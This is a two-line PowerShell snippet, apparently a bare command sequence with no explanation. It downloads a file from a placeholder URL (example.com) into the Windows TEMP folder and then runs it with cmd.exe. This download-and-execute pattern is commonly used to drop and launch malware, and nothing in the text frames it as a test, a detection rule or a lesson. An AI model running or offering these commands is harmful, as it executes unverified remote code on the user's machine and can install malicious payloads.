iwr https://example.com/x -OutFile "$env:TEMP\a.tmp"
cmd.exe /c "$env:TEMP\a.tmp"
